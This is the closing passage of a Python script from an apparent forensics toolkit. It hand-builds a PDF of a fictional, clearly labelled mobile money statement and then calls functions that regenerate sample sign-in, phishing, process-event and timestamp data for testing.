        out.append(words(left, 40, "Fictional sample from the DFIR Python Toolkit. Not issued by, or connected with, any real provider. Statement Verification Code: SAMPLE00", 8))

    objects = [b"<</Type/Catalog/Pages 2 0 R>>", b"", b"<</Type/Font/Subtype/Type1/BaseFont/Helvetica/Encoding/WinAnsiEncoding>>",
               b"<</Type/Font/Subtype/Type1/BaseFont/Helvetica-Bold/Encoding/WinAnsiEncoding>>",
               b"<</Title(Fictional mobile money statement)/Subject(Invented sample data for software testing)>>"]
    kids = []
    for out in pages:
        stream = "\n".join(out).encode("cp1252")
        objects.append(b"<</Length %d>>stream\n%s\nendstream" % (len(stream), stream))
        objects.append(f"<</Type/Page/Parent 2 0 R/MediaBox[0 0 {width} {height}]/Resources<</Font<</F1 3 0 R/F2 4 0 R>>>>/Contents {len(objects)} 0 R>>".encode())
        kids.append(f"{len(objects)} 0 R")
    objects[1] = f"<</Type/Pages/Count {len(kids)}/Kids[{' '.join(kids)}]>>".encode()
    data, offsets = b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n", []
    for number, body in enumerate(objects, 1):
        offsets.append(len(data))
        data += b"%d 0 obj\n%s\nendobj\n" % (number, body)
    table_start = len(data)
    data += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1) + b"".join(b"%010d 00000 n \n" % offset for offset in offsets)
    path.write_bytes(data + b"trailer<</Size %d/Root 1 0 R/Info 5 0 R>>\nstartxref\n%d\n%%%%EOF\n" % (len(objects) + 1, table_start))


if __name__ == "__main__":
    signins()
    phishing()
    process_events()
    timestamps()
    mobile_money()
    print("Samples rebuilt in", HERE)
